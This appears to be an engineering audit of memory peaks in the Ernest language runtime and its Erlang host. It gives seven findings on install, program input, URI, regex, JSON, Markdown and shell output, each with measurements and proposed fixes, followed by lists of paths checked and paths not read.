W1. `ern install dir` holds every file of the package's directory in memory at once. Predates 0.14.0.
- Place: `src/shell/ernest/install.ern:343-372` (`copied/2` reads each file with `Fs.read` into `Unpack.Rules.Written`); `Rules.staged` (`unpack/rules.ern:284`) writes them all from that one list.
- Input: a package directory whose `priv/big` is 10 or 100 MB, installed into a private `make install` prefix of the clone.
- Did: empty 121 MB; 10 MB 130 (+9); 100 MB 223 (+102).
- Promise: §11.9 copies the five names; no whole value.
- Fix: keep judging from the entries; no check needs a file's bytes. Copy each file into staging with `Fs.copy`, the host's 64 KB loop (+2 MB at 100 MB). `Written` holds bytes and the archive's fix is reworking it: one form for both paths.

W2. A program's input is copied twice by the host's port and held a third time by the helper: `Os.run`'s input and `Os.write`. Predates 0.14.0.
- Place: `src/runtime/ern_os.erl:27` (`?INPUT_MOST` 4 GB) and `input/5` (lines 255, 516) give a whole write as one `i` frame; `c_src/ern_exec.c:1289, 1334`, the helper reads fd 0 whenever it can, into `pending`, which grows to twice its size (line 503).
- Input: a file's bytes (`Fs.read` alone +96) given as a command's input or in one `Os.write`.
- Did: `Os.run` input to `wc -c`: 10 MB 133 (+32); 100 MB node 387 (+286), helper 18 MB more. One `Os.write` to `wc -c`: 10 MB 129 (+28); 100 MB 388 (+287), helper 34 MB more. `Os.run` to `cat`, 100 MB in and out: node 485, helper 98, tree 580, resting 105.
- Host alone: one `port_command/2` of a 100 MB binary to a `spawn_executable` port, `{packet,4}` or `stream`, 356-362 against 71 at rest (+285); `erlang:memory(binary)` 199 MB after the call, the port's queue holding a copy. As 64 KiB commands, the caller held while the port is busy: 169 (+98, the binary alone). Standard output's port does not copy.
- Promise: E.23, a write's bytes wait until the program takes them, "nothing bounds what waits so"; no copies promised.
- Fix: give a write to the helper a piece at a time, at most its `CHUNK` of 65,536 bytes, each the next part of the caller's `Bytes` (no copy), the next once the helper's `a` says the program took the last, the input's end after the last piece. The port's queue and `pending` then hold one piece at most.

W3. `Uri.percentDecode` and `Uri.parseQuery` make a list of every part before decoding. Predates 0.14.0 (`percentDecode` since 0.13.0, `parseQuery` since 0.14.0).
- Place: `src/libs/uri/uri.ern:236-251` (`octetsDecoded` calls `Bytes.split` at every `%`, then `decoded/2`); `428-461` (`parseQuery` splits at every `&`, `pairsOf` recurses once per pair, each side through `Bytes.replace` and `octetsDecoded`).
- Input: `%41` repeated, as a far end may send; `a=1&` repeated.
- Did: `percentDecode` 10 MB 922 (+821) for a 3.3 MB answer; 100 MB 7,188 (+7,087) for 33 MB. `parseQuery` 10 MB 2,185 (+2,081) for 2.5M pairs, 220 MB flat (9.5x the work); 100 MB 11,520 (+11,416), 21 s.
- Host alone: `binary:split/3` of the 100 MB text makes 33M parts, 1,333 MB flat, peak 3,987; `uri_string:percent_decode/1` 3,175, no fix. An Erlang decode that finds each `%` from where the last ended (`binary:match/3` with a scope) and appends: 100 MB 198 (+125); 10 MB 87 (resting 73).
- Promise: G.12, a whole value, the decoding "Ernest alone".
- Fix: find each `%` from where the last ended and append the run and its octet, no list of parts; `parseQuery` gathers its pairs in a loop of constant stack and reverses them once.

W4. `Regex.replace`, `split` and `findAll` peak at about 9.5 times the input plus the value, most of it the host's global search, which recurses once per match. Predates 0.14.0.
- Place: `src/libs/regex/ern_regex.erl:60-76` (`every/2`: `re:run` global with every index, then `cut/5`'s list); `regex.ern:274-390`.
- Input: base64 text in lines of 76, pattern `"\n"`: 131,579 matches at 10 MB, 1,315,790 at 100 MB.
- Did: `replace` with a space 10 MB 296 (+194), 100 MB 2,010 (+1,908) for a 101 MB answer; `split` 10 MB 286 (+180), 100 MB 2,092 (+1,986) for 105 MB flat.
- Host alone, same text: `re:run` global 1,509 (+1,436) for 73 MB of matches; `re:replace` global 1,661; `re:split` 1,589. `re.erl`'s `loopexec/8` is not tail recursive. A constant-stack loop of `re:run` from an offset: 613 (+540), only with a pattern compiled without unicode; with unicode, as Regex compiles every pattern, it did not finish 10 MB in 3 minutes. The host's own loop tells `re:internal_run/4` which call is its first; no public option does.
- Promise: G.13, a whole value.
- Fix: the host's: an OTP report through `docs/otp_bugs.md`'s queue, that `re`'s global search keeps a frame per match; meanwhile a sentence in G.13, or nothing.

W5. `Json.parse` peaks at about 39 times its text, 6.7 times the value it answers: the host's decoder on top of the floor. Predates 0.14.0.
- Place: `src/libs/json/ern_json.erl:39-48` (`json:decode/3` with decoders that build tagged `Json.Value` terms).
- Input: an array of six-member objects (847,108 at 100 MB).
- Did: 10 MB 495 (+393); 100 MB 3,958 (+3,856) for a value of 577 MB flat. Encoding it again +850, within the floor.
- Host alone: `json:decode/1` of the 100 MB text 2,213 (+2,140 over 73) for 394 MB flat, 5.4x; `erlang:memory(total)` peaked at 1,505, the rest the allocator's. `ern_json:decode/1` under plain `erl` 3,136 (+3,063) for 577 MB; the Ernest job adds about a fifth. A heap presized to 5x the text cut the host's peak to 1,503, by guessing the value's size; not to build on.
- Promise: G.6, a whole value.
- Fix: none on Ernest's side; the host has no decoder that builds its value without the collector's copies, `json:decode_start/3` streaming the text, not the value. A narrower promise would be a sentence in §10, which already states the collections.

W6. `Markdown.parse` peaks at 7 to 10 times the text plus its value. Predates 0.14.0. Cause read from the code, not traced.
- Place: `src/libs/markdown/markdown.ern:251-300`: `parse` builds `located`'s leaves and drops them; `blocks/2` recurses once per block and holds every frame until the text ends; each line taken apart as a list of characters (`String.toList`, lines 365-821).
- Input: a section (a heading, a paragraph, a list, a code block) repeated.
- Did: 1 MB 166 (+65), value 5 MB flat; 10 MB 650 (+549), 161,940 blocks, 55 MB flat, 8.5 s. `String.lines` alone of the 10 MB 201 (+99), the floor.
- Promise: G.2, a whole value.
- Fix: `parse` skips `located`'s leaves, and gathers the blocks in a loop of constant stack; the gain unmeasured until the fix runs.

W7. The shell's screen copies every write a program makes. Predates 0.14.0.
- Place: `src/shell/ernest/shell.ern:1460`, `1539`: `String.fromUtf8Piece(showing.cut <> bytes)` makes a new binary even where no character was cut.
- Input: one input piped to `ern shell`: `Io.write(Bytes.repeat(<<65>>, n))`.
- Did: resting 120; 10 MB 137 (+17); 100 MB 308 (+188). The same write under `ern run` +96.
- Promise: §11.2's line mode is a pass-through to standard output, no whole value.
- Fix: join only where the screen holds a cut character.

#### Checked and sound

At 100 MB unless noted; resting 101-105.
- Files: `Fs.read` 198 (+96, the value); `Fs.write` 197 (+95); `Fs.copy` 104 (+2), `file:copy` between raw handles.
- Programs: `Os.run` output 296 (+192, the pieces and the joined value), 10 MB 124; `Os.start` output read piece by piece and dropped 104, flat.
- Sockets: `Tcp`, one 100 MB write to a reader in the same program that drops each piece, 197 (+93); over TLS 302 (+191, the value and the host's records, which E.18 says the host holds).
- Peers, a 100 MB `Bytes` to a process on a second node of this machine: one way sender 246 (+132), receiver 247 (+131); there and back sender 388 (+271, two values), echo 245 (+130); at 10 MB 128 / 137 one way, 150 / 138 there and back.
- Standard input and output: `Io.readLine` over 1.3M lines 104, flat; one 100 MB line 200 (+96); `Io.read` 103, flat; `Io.write` and `Io.writeError` of one 100 MB write, to a file and to a pipe drained after 2 s, 197-199 (+96); `ern shell` reading 100 MB of blank lines from a pipe 123 against 118, in 35 s.
- Tests: `Test.capture` of 100 MB in 64 KiB pieces 294 (+192), 10 MB 126; `ern test` with a case that writes 100 MB 104, flat.
- Libraries: `Base64.encode` 524 (+422, input 100 and value 133, the host's growing binary); `Base64.decode` of 133 MB 324 (+222); `Crypto.sha256` 197 (+95); `Uri.percentEncode` of random bytes 433 (+331, input and a 248 MB value); `String.split` / `String.replace` on `"\n"` 621 / 685 (+519 / +583), within the floor, each 17.5 s, as they work on graphemes.

#### Not read

- `ern unpack` and `ern install`'s archive path: the other agent's.
- Source-reading jobs (build, doc, format, `:load`): out of scope. In passing: a piped shell input that stays unfinished is read again at every line, so its time grows with the square of its length: 250, 500 and 1,000 comment-only lines took 0.9, 2.1 and 7.2 s, memory flat.
- `Code.load`: compiled code the host loads whole.
- Needing a terminal or an attached session: the attached shell, the live region, `Os.startTerminal` (by reading, W2's input path).
- On paths measured, not measured themselves: `Json.format` (as `encode`), `Regex.findAll` (through `every/2`), `Markdown.render` and `roff`, `Uri.parse`.
- No input of a user's size: `Proxy` (forwards each message by reference; read only), `Ets`, `Ansi`, `Time`, `Utilization`.
- `Tcp` reading against a far end that writes faster than the program reads: not measured beyond the in-program reader; E.18 has the host take one piece per read.
- `ernest.conf` and `package.conf`: small files read by the host's json.
